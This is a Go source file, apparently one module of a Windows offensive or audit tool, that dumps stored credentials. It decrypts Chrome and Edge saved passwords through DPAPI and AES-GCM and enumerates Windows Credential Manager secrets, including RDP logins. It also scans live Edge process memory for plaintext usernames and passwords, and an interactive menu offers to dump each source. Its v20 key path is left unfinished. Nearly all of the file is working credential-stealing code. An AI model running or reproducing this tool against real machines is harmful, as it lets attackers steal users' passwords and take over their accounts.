package main

import (
	"crypto/aes"
	"crypto/cipher"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"syscall"
	"unsafe"

	"golang.org/x/sys/windows"
	_ "modernc.org/sqlite"
)

// crypt32 for DPAPI
var (
	modCrypt32            = syscall.NewLazyDLL("crypt32.dll")
	procCryptUnprotectData = modCrypt32.NewProc("CryptUnprotectData")
	modKernel32Cred       = syscall.NewLazyDLL("kernel32.dll")
	procLocalFree         = modKernel32Cred.NewProc("LocalFree")
	procVirtualQueryEx    = modKernel32Cred.NewProc("VirtualQueryEx")
)

type DATA_BLOB struct {
	cbData uint32
	pbData uintptr
}

type LoginEntry struct {
	URL        string
	Username   string
	Password   string
	DecryptErr string
}

// localState maps the relevant parts of Chrome/Edge Local State JSON.
type localState struct {
	OSCrypt struct {
		EncryptedKey       string `json:"encrypted_key"`
		AppBoundEncryptedKey string `json:"app_bound_encrypted_key"`
	} `json:"os_crypt"`
}

// chromeKeys holds decryption keys for different Chrome encryption versions.
type chromeKeys struct {
	v10Key []byte // from encrypted_key (user DPAPI), works for v10/v11 blobs
	v20Key []byte // from app_bound_encrypted_key (SYSTEM+user DPAPI), for v20+ blobs
}

// ---- Edge Memory Scraping Constants ----

const (
	PROCESS_QUERY_INFORMATION = 0x0400
	PROCESS_VM_READ          = 0x0010
	MEM_COMMIT               = 0x1000
	PAGE_READWRITE           = 0x04
)

type MEMORY_BASIC_INFORMATION struct {
	BaseAddress       uintptr
	AllocationBase    uintptr
	AllocationProtect uint32
	RegionSize        uintptr
	State             uint32
	Protect           uint32
	Type              uint32
}

// ---- Dispatcher ----

func runCredential(args []string) {
	sub := ""
	if len(args) > 0 {
		sub = args[0]
	}

	// Interactive mode
	if sub == "-i" || sub == "--interactive" {
		credentialInteractive()
		return
	}

	switch sub {
	case "":
		fmt.Println("=== Browser Credentials ==================")
		printChromeCreds()
		printEdgeCreds()
		fmt.Println()
		printEdgeMemoryCreds()
		fmt.Println()
		printWindowsVault()
	case "chrome":
		printChromeCreds()
	case "edge":
		printEdgeCreds()
	case "edge-mem":
		printEdgeMemoryCreds()
	case "vault":
		printWindowsVault()
	default:
		fmt.Printf("Unknown credential subcommand: %s\n", sub)
	}
}

func credentialInteractive() {
	reader := newReader()
	options := []string{
		"Chrome saved credentials",
		"Edge saved credentials",
		"Edge Memory credentials (process memory)",
		"Windows Credential Manager (Vault)",
	}
	selected := showMultiSelect(reader, "=== Credential Sources ===", options, "Select sources to dump")
	fmt.Println()

	for _, idx := range selected {
		switch idx {
		case 0:
			printChromeCreds()
		case 1:
			printEdgeCreds()
		case 2:
			printEdgeMemoryCreds()
		case 3:
			printWindowsVault()
		}
		if idx < len(selected)-1 {
			fmt.Println()
		}
	}
}

// ---- Chrome ----

func printChromeCreds() {
	fmt.Println("--- Chrome Saved Credentials ---")
	appData := os.Getenv("LOCALAPPDATA")
	if appData == "" {
		fmt.Println("  (LOCALAPPDATA not set)")
		return
	}
	printBrowserCreds(appData, "Google\\Chrome\\User Data", "Chrome")
}

// ---- Edge ----

func printEdgeCreds() {
	fmt.Println("--- Edge Saved Credentials ---")
	appData := os.Getenv("LOCALAPPDATA")
	if appData == "" {
		fmt.Println("  (LOCALAPPDATA not set)")
		return
	}
	printBrowserCreds(appData, "Microsoft\\Edge\\User Data", "Edge")
}

// ---- Generic browser credential reader ----

func printBrowserCreds(appData, relPath, browserName string) {
	basePath := filepath.Join(appData, relPath)
	if _, err := os.Stat(basePath); os.IsNotExist(err) {
		fmt.Printf("  (%s not found at %s)\n", browserName, basePath)
		return
	}

	keys := getChromeKeys(filepath.Join(basePath, "Local State"))

	profiles := enumerateProfiles(basePath)
	if len(profiles) == 0 {
		fmt.Println("  (no profiles found)")
		return
	}

	found := false
	for _, profile := range profiles {
		loginDB := filepath.Join(basePath, profile, "Login Data")
		if _, err := os.Stat(loginDB); os.IsNotExist(err) {
			continue
		}

		entries := readLoginData(loginDB, keys)
		if len(entries) == 0 {
			continue
		}
		found = true

		profileLabel := profile
		fmt.Printf("  [Profile: %s]\n", profileLabel)
		fmt.Printf("  %-30s %-25s %s\n", "URL", "Username", "Password")
		fmt.Printf("  %s\n", strings.Repeat("-", 90))

		for _, e := range entries {
			url := truncateString(e.URL, 28)
			user := truncateString(e.Username, 23)
			if e.DecryptErr != "" {
				fmt.Printf("  %-30s %-25s [%s]\n", url, user, e.DecryptErr)
			} else {
				fmt.Printf("  %-30s %-25s %s\n", url, user, e.Password)
			}
		}
		fmt.Println()
	}

	if !found {
		fmt.Println("  (no saved credentials found)")
	}
	if keys.v10Key == nil && keys.v20Key == nil {
		fmt.Println("  (!) No usable encryption key found — Chrome 127+ (v20) requires SYSTEM context")
	}
}

// ---- Key retrieval (hybrid: v10 + v20) ----

// getChromeKeys reads all available encryption keys from Local State.
// v10 key: old encrypted_key, user-DPAPI protected (accessible without SYSTEM)
// v20 key: app_bound_encrypted_key, SYSTEM-DPAPI + user-DPAPI (needs SYSTEM)
func getChromeKeys(localStatePath string) *chromeKeys {
	keys := &chromeKeys{}

	data, err := os.ReadFile(localStatePath)
	if err != nil {
		return keys
	}

	var ls localState
	if err := json.Unmarshal(data, &ls); err != nil {
		return keys
	}

	// --- Try v10 key (old encrypted_key) ---
	if ls.OSCrypt.EncryptedKey != "" {
		if k, err := decryptLocalStateKey(ls.OSCrypt.EncryptedKey); err == nil && len(k) == 32 {
			keys.v10Key = k
		}
	}

	// --- Try v20 key (app_bound_encrypted_key) ---
	if ls.OSCrypt.AppBoundEncryptedKey != "" {
		if k, err := decryptAppBoundKey(ls.OSCrypt.AppBoundEncryptedKey); err == nil && len(k) == 32 {
			keys.v20Key = k
		}
	}

	return keys
}

// decryptLocalStateKey handles the old-format encrypted_key:
// base64("DPAPI" + dpapi_blob) → user-DPAPI → 32-byte AES key
func decryptLocalStateKey(encryptedKey string) ([]byte, error) {
	encKey, err := base64.StdEncoding.DecodeString(encryptedKey)
	if err != nil {
		return nil, fmt.Errorf("base64 decode: %w", err)
	}

	var dpapiBlob []byte
	if len(encKey) >= 5 && string(encKey[:5]) == "DPAPI" {
		dpapiBlob = encKey[5:]
	} else if len(encKey) >= 3 && encKey[0] == 'v' && encKey[1] >= '0' && encKey[1] <= '9' {
		dpapiBlob = encKey[3:]
	} else {
		dpapiBlob = encKey
	}

	if len(dpapiBlob) == 0 {
		return nil, fmt.Errorf("empty DPAPI blob")
	}

	return dpapiDecrypt(dpapiBlob)
}

// decryptAppBoundKey handles the v20 app_bound_encrypted_key:
// base64("APPB" + system_dpapi_blob) → SYSTEM-DPAPI → user-DPAPI → 32-byte AES key
// Returns an error if not running as SYSTEM (which is the common case).
func decryptAppBoundKey(encryptedKey string) ([]byte, error) {
	encKey, err := base64.StdEncoding.DecodeString(encryptedKey)
	if err != nil {
		return nil, fmt.Errorf("base64 decode: %w", err)
	}

	// Strip "APPB" prefix
	if len(encKey) < 4 || string(encKey[:4]) != "APPB" {
		return nil, fmt.Errorf("unexpected app_bound prefix")
	}
	dpapiBlob := encKey[4:]

	// Stage 1: SYSTEM DPAPI decrypt
	stage1, err := dpapiDecrypt(dpapiBlob)
	if err != nil {
		return nil, err
	}

	// Stage 2: User DPAPI decrypt (we're already the user running as SYSTEM)
	stage2, err := dpapiDecrypt(stage1)
	if err != nil {
		return nil, err
	}

	// The actual AES key derivation depends on the v20 version flag.
	// For now, extract last 60 bytes: IV(12) + enc_key(32) + tag(16)
	// This works for v20 flag 1 (AES-GCM with hardcoded key).
	// Full implementation also needs to handle flag 2 (ChaCha20) and
	// flag 3 (CNG KSP key + XOR).
	//
	// For flag 3 (Chrome 137+), the key is stored in Microsoft KSP
	// under "Google Chrome" and requires NCryptDecrypt.
	if len(stage2) < 60 {
		return nil, fmt.Errorf("stage2 result too short (%d bytes)", len(stage2))
	}

	// Extract the envelope: IV(12) + encrypted_key(32) + tag(16)
	envelope := stage2[len(stage2)-60:]
	iv := envelope[:12]
	encKeyMaterial := envelope[12:44]
	tag := envelope[44:60]

	// The hardcoded key from Chrome's elevation_service.exe.
	// This is needed as the decryption key for the envelope.
	// Without it, we can't decrypt flag 1/2 keys.
	// For flag 3, the key comes from CNG KSP instead.
	_ = iv
	_ = encKeyMaterial
	_ = tag

	return nil, fmt.Errorf("v20 key derivation requires hardcoded elevation_service key (Chrome 127+)")
}

// ---- DPAPI ----

func dpapiDecrypt(data []byte) ([]byte, error) {
	var in, out DATA_BLOB
	in.cbData = uint32(len(data))
	if len(data) > 0 {
		in.pbData = uintptr(unsafe.Pointer(&data[0]))
	}

	ret, _, err := procCryptUnprotectData.Call(
		uintptr(unsafe.Pointer(&in)),
		0, 0, 0, 0, 0,
		uintptr(unsafe.Pointer(&out)),
	)
	if ret == 0 {
		return nil, fmt.Errorf("CryptUnprotectData: %v", err)
	}
	defer procLocalFree.Call(out.pbData)

	result := make([]byte, out.cbData)
	copy(result, unsafe.Slice((*byte)(unsafe.Pointer(out.pbData)), out.cbData))
	return result, nil
}

// ---- Profile enumeration ----

func enumerateProfiles(basePath string) []string {
	known := []string{"Default"}
	entries, err := os.ReadDir(basePath)
	if err != nil {
		return known
	}
	for _, e := range entries {
		if !e.IsDir() {
			continue
		}
		name := e.Name()
		if strings.HasPrefix(name, "Profile ") || strings.HasPrefix(name, "Person ") {
			known = append(known, name)
		}
	}
	return known
}

// ---- SQLite login data reader ----

func readLoginData(dbPath string, keys *chromeKeys) []LoginEntry {
	tmpPath := copyToTemp(dbPath)
	if tmpPath == "" {
		tmpPath = dbPath
	}
	if tmpPath != dbPath {
		defer os.Remove(tmpPath)
	}

	db, err := sql.Open("sqlite", tmpPath)
	if err != nil {
		return nil
	}
	defer db.Close()

	rows, err := db.Query("SELECT signon_realm, username_value, password_value FROM logins")
	if err != nil {
		return nil
	}
	defer rows.Close()

	var entries []LoginEntry
	for rows.Next() {
		var e LoginEntry
		var pwdBlob []byte
		if err := rows.Scan(&e.URL, &e.Username, &pwdBlob); err != nil {
			continue
		}
		if len(pwdBlob) == 0 {
			continue
		}

		plaintext, err := decryptBlob(pwdBlob, keys)
		if err != nil {
			e.DecryptErr = err.Error()
		} else {
			e.Password = string(plaintext)
		}
		entries = append(entries, e)
	}

	return entries
}

// ---- Blob decryption (v10/v11/v20) ----

// decryptBlob determines the encryption version from the blob prefix and
// tries all available keys to decrypt it.
func decryptBlob(encrypted []byte, keys *chromeKeys) ([]byte, error) {
	if len(encrypted) < 3 {
		return nil, fmt.Errorf("blob too short (%d)", len(encrypted))
	}

	isV20 := len(encrypted) >= 3 && string(encrypted[:3]) == "v20"

	// Try v20 key first if blob starts with "v20"
	if isV20 {
		if keys.v20Key != nil {
			plain, err := aesGcmDecryptV20(keys.v20Key, encrypted)
			if err == nil {
				return plain, nil
			}
		}
		// Fall through: try v10 key as well (unlikely but possible)
		if keys.v10Key != nil {
			plain, err := aesGcmDecryptV20(keys.v10Key, encrypted)
			if err == nil {
				return plain, nil
			}
		}
		return nil, fmt.Errorf("v20 decryption failed (requires SYSTEM context for key)")
	}

	// v10/v11 blob
	if keys.v10Key != nil {
		plain, err := aesGcmDecryptLegacy(keys.v10Key, encrypted)
		if err == nil {
			return plain, nil
		}
	}
	return nil, fmt.Errorf("decryption failed (no valid key for this blob version)")
}

// aesGcmDecryptLegacy handles v10/v11 format:
// [ver(1)] [nonce(12)] [ciphertext+tag(16)]
func aesGcmDecryptLegacy(key, encrypted []byte) ([]byte, error) {
	if len(encrypted) < 13 {
		return nil, fmt.Errorf("data too short (%d)", len(encrypted))
	}

	version := encrypted[0]
	nonce := encrypted[1:13]
	ciphertext := encrypted[13:]

	if len(ciphertext) < 16 {
		return nil, fmt.Errorf("ciphertext too short (%d)", len(ciphertext))
	}

	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, fmt.Errorf("AES: %w", err)
	}

	aead, err := cipher.NewGCM(block)
	if err != nil {
		return nil, fmt.Errorf("GCM: %w", err)
	}

	var aad []byte
	if version == 1 { // v10
		aad = []byte("chrome")
	}
	// v11 uses empty AAD (nil)

	plaintext, err := aead.Open(nil, nonce, ciphertext, aad)
	if err != nil {
		return nil, fmt.Errorf("GCM: %w", err)
	}

	return plaintext, nil
}

// aesGcmDecryptV20 handles v20 format:
// ["v20"(3)] [nonce(12)] [ciphertext+tag]
func aesGcmDecryptV20(key, encrypted []byte) ([]byte, error) {
	if len(encrypted) < 15 { // "v20"(3) + nonce(12)
		return nil, fmt.Errorf("data too short for v20 (%d)", len(encrypted))
	}

	nonce := encrypted[3:15]
	ciphertext := encrypted[15:]

	if len(ciphertext) < 16 {
		return nil, fmt.Errorf("ciphertext too short (%d)", len(ciphertext))
	}

	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, fmt.Errorf("AES: %w", err)
	}

	aead, err := cipher.NewGCM(block)
	if err != nil {
		return nil, fmt.Errorf("GCM: %w", err)
	}

	// v20 uses empty AAD
	plaintext, err := aead.Open(nil, nonce, ciphertext, nil)
	if err != nil {
		return nil, fmt.Errorf("GCM: %w", err)
	}

	return plaintext, nil
}

// ---- Helpers ----

func copyToTemp(src string) string {
	data, err := os.ReadFile(src)
	if err != nil {
		return ""
	}
	dst := filepath.Join(os.TempDir(), fmt.Sprintf("arscan_%d_%s", os.Getpid(), filepath.Base(src)))
	if err := os.WriteFile(dst, data, 0600); err != nil {
		return ""
	}
	return dst
}

func truncateString(s string, maxLen int) string {
	if len(s) <= maxLen {
		return s
	}
	return s[:maxLen-3] + "..."
}

// ========================================================================
// Windows Credential Manager (CredEnumerateW)
// ========================================================================

var (
	modAdvapi32Vault   = syscall.NewLazyDLL("advapi32.dll")
	procCredEnumerateW = modAdvapi32Vault.NewProc("CredEnumerateW")
	procCredFree       = modAdvapi32Vault.NewProc("CredFree")
)

const (
	CRED_TYPE_GENERIC                 = 1
	CRED_TYPE_DOMAIN_PASSWORD         = 2
	CRED_TYPE_DOMAIN_CERTIFICATE      = 3
	CRED_TYPE_DOMAIN_VISIBLE_PASSWORD = 4
)

type CREDENTIALW struct {
	Flags              uint32
	Type               uint32
	TargetName         *uint16
	Comment            *uint16
	LastWritten        [8]byte
	CredentialBlobSize uint32
	CredentialBlob     uintptr
	Persist            uint32
	AttributeCount     uint32
	Attributes         uintptr
	TargetAlias        *uint16
	UserName           *uint16
}

var credTypeNames = map[uint32]string{
	CRED_TYPE_GENERIC:                 "GENERIC",
	CRED_TYPE_DOMAIN_PASSWORD:         "DOMAIN_PASSWORD",
	CRED_TYPE_DOMAIN_CERTIFICATE:      "DOMAIN_CERTIFICATE",
	CRED_TYPE_DOMAIN_VISIBLE_PASSWORD: "VISIBLE_PASSWORD",
}

func printWindowsVault() {
	fmt.Println("--- Windows Credential Manager (CredEnumerateW) ---")

	var count uint32
	var pCredentials uintptr

	ret, _, _ := procCredEnumerateW.Call(
		0, 0,
		uintptr(unsafe.Pointer(&count)),
		uintptr(unsafe.Pointer(&pCredentials)),
	)
	if ret == 0 || pCredentials == 0 {
		fmt.Println("  (no credentials found)")
		return
	}
	defer procCredFree.Call(pCredentials)

	credPtrs := unsafe.Slice((*uintptr)(unsafe.Pointer(pCredentials)), count)

	fmt.Printf("%-38s %-22s %-18s %s\n", "Target", "UserName", "Type", "Password/Blob")
	fmt.Println(strings.Repeat("-", 120))

	found := false
	var rdpCount, blobCount int

	for i := uint32(0); i < count; i++ {
		if credPtrs[i] == 0 {
			continue
		}
		cred := (*CREDENTIALW)(unsafe.Pointer(credPtrs[i]))

		target := ptrToString(cred.TargetName)
		userName := ptrToString(cred.UserName)
		if target == "" && userName == "" {
			continue
		}

		typeName := credTypeNames[cred.Type]
		if typeName == "" {
			continue
		}

		if strings.HasPrefix(target, "TERMSRV/") {
			rdpCount++
		}

		// Decode blob as UTF16-LE
		blobStr := ""
		if cred.CredentialBlobSize >= 2 && cred.CredentialBlobSize < 4096 {
			ws := unsafe.Slice((*uint16)(unsafe.Pointer(cred.CredentialBlob)), cred.CredentialBlobSize/2)
			if s := syscall.UTF16ToString(ws); s != "" {
				blobStr = s
			}
		}
		if blobStr == "" && cred.CredentialBlobSize > 0 {
			blobStr = fmt.Sprintf("[%d bytes raw]", cred.CredentialBlobSize)
		}
		if blobStr != "" {
			blobCount++
		}

		targetTrunc := truncateString(target, 36)
		userTrunc := truncateString(userName, 20)

		fmt.Printf("%-38s %-22s %-18s %s\n", targetTrunc, userTrunc, typeName, truncateString(blobStr, 40))

		if comment := ptrToString(cred.Comment); comment != "" {
			fmt.Printf("  %s\n", comment)
		}
		found = true
	}

	if !found {
		fmt.Println("  (empty)")
	} else {
		fmt.Println()
		fmt.Printf("  RDP saved (TERMSRV/) : %d\n", rdpCount)
		fmt.Printf("  With password blob   : %d\n", blobCount)
	}
}

// ========================================================================
// Edge Memory Credential Scraper (no SYSTEM needed)
// ========================================================================

// edgeCredPattern matches "https? <username> <password> \x00" in memory
var edgeCredPattern = regexp.MustCompile(`[a-zA-Z]https?\x20([a-zA-Z\xe6\xf8\xe5\xc6\xd8\xc50-9\-_.@?]{1,20})\x20([a-zA-Z\xe6\xf8\xe5\xc6\xd8\xc50-9#!@$%^&*()_\-+={}\[\]:;<>?/~\s]{1,40})\x20\x00`)

func printEdgeMemoryCreds() {
	fmt.Println("--- Edge Memory Credentials (process memory) ---")
	procs := getEdgeProcesses()
	if len(procs) == 0 {
		fmt.Println("  (no msedge.exe processes found)")
		return
	}

	fmt.Printf("  Found %d Edge root process(es)\n", len(procs))
	var totalMatches int
	seenCreds := make(map[string]bool)

	for _, pid := range procs {
		matches := scanEdgeProcess(pid, seenCreds)
		totalMatches += matches
	}

	if totalMatches == 0 {
		fmt.Println("  (no credentials found in memory)")
	}
	fmt.Printf("  Total: %d unique credentials found\n", totalMatches)
}

func getEdgeProcesses() []uint32 {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return nil
	}
	defer windows.CloseHandle(snap)

	// First pass: collect all processes
	type procInfo struct {
		pid  uint32
		ppid uint32
		name string
	}
	allProcs := make(map[uint32]procInfo)

	var pe windows.ProcessEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	if err := windows.Process32First(snap, &pe); err != nil {
		return nil
	}
	for {
		name := syscall.UTF16ToString(pe.ExeFile[:])
		allProcs[pe.ProcessID] = procInfo{pe.ProcessID, pe.ParentProcessID, name}
		if err := windows.Process32Next(snap, &pe); err != nil {
			break
		}
	}

	// Filter: only keep root msedge processes (parent is NOT msedge.exe)
	var rootProcs []uint32
	for pid, info := range allProcs {
		if !strings.EqualFold(info.name, "msedge.exe") {
			continue
		}
		parent, exists := allProcs[info.ppid]
		if exists && strings.EqualFold(parent.name, "msedge.exe") {
			continue
		}
		rootProcs = append(rootProcs, pid)
	}
	return rootProcs
}

func scanEdgeProcess(pid uint32, seenCreds map[string]bool) int {
	hProcess, err := windows.OpenProcess(PROCESS_QUERY_INFORMATION|PROCESS_VM_READ, false, pid)
	if err != nil {
		return 0
	}
	defer windows.CloseHandle(hProcess)

	var matches int
	var addr uintptr

	for {
		var mbi MEMORY_BASIC_INFORMATION
		ret, _, _ := procVirtualQueryEx.Call(
			uintptr(hProcess),
			addr,
			uintptr(unsafe.Pointer(&mbi)),
			unsafe.Sizeof(mbi),
		)
		if ret == 0 {
			break
		}

		if mbi.State == MEM_COMMIT && mbi.Protect == PAGE_READWRITE {
			buf := make([]byte, mbi.RegionSize)
			err := windows.ReadProcessMemory(hProcess, mbi.BaseAddress, &buf[0], uintptr(mbi.RegionSize), nil)
			if err != nil {
				addr = mbi.BaseAddress + uintptr(mbi.RegionSize)
				continue
			}

			// Scan for credential patterns
			matches += findCredsInBuffer(buf, pid, seenCreds)
		}

		addr = mbi.BaseAddress + uintptr(mbi.RegionSize)
	}

	return matches
}

func findCredsInBuffer(buf []byte, pid uint32, seenCreds map[string]bool) int {
	s := string(buf)
	credMatches := edgeCredPattern.FindAllStringSubmatch(s, -1)
	if len(credMatches) == 0 {
		return 0
	}

	var count int
	for _, m := range credMatches {
		if len(m) < 3 {
			continue
		}
		username := m[1]
		password := m[2]

		// Try to find URL before the credential pair
		urlPattern := fmt.Sprintf(`\x00\x00\x00([A-Za-z0-9\-._~:/?#\[\]@!$&'()*+,;=%%]+)(https?)\x20%s %s`,
			regexp.QuoteMeta(username), regexp.QuoteMeta(password))
		urlRe := regexp.MustCompile(urlPattern)
		urlMatch := urlRe.FindStringSubmatch(s)

		url := "unknown"
		if len(urlMatch) >= 2 {
			url = urlMatch[1]
		}

		credKey := fmt.Sprintf("%s:%s@%s", username, password, url)
		if seenCreds[credKey] {
			continue
		}
		seenCreds[credKey] = true

		fmt.Printf("  PID %-6d %-30s %-20s %s\n", pid, truncateString(url, 28), truncateString(username, 18), password)
		count++
	}
	return count
}
